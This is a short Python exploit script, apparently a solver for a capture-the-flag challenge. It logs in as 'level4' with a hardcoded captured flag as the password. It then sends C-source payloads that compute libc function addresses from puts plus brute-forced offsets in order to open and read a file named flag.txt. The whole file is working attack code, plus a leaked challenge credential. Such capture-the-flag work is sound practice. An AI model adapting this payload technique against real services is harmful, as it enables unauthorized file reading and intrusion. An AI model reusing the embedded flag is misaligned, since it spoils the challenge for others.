#!/usr/bin/env python3
from probe_chain import FLAG_RE, run_payload

USER = "level4"
PASSWORD = "FLAG-BE79t326XS03122r5A4206tv395P64WB"
PORT = 10257


def src(off):
    return f'extern puts();char*p=strdup("aaaaatxtAAAAAAAAAAAAAAAAAAAA");long(*c)()=puts+{off};*(int*)p=0x67616c66;*(p+4)=46;*(p+8)=0;c(1,1,p,c(0,c(2,p,0),p,37));'


def main():
    for off in ("645792", "664496", "664752", "664432", "671152", "663984"):
        payload = src(off)
        print("=====", off, "len", len(payload), "=====")
        out = run_payload(USER, PASSWORD, PORT, payload, wait=2.0)
        print(out)
        fs = FLAG_RE.findall(out)
        print("FLAGS", fs)
        if fs:
            break


if __name__ == "__main__":
    main()
